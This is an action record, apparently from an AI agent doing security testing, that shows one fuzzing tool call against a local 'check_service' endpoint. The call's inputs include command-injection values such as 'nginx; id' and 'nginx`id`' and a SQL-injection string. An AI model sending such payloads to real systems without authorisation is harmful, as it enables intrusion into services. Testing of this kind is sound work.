# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"body":"{\"service_name\": \"{{params(name)}}\"}","concurrent":3,"fuzztag":true,"headers":{"Content-Type":"application/json"},"max-requests":10,"method":"POST","timeout":10,"url":"http://127.0.0.1:32864/check_service","variables":{"name":["apache","mysql","nginx","ssh","nginx; id","nginx \u0026\u0026 id","nginx | id","nginx`id`","nonexistent_service","' or '1'='1"]}},"identifier":"check_service_probe"}
```

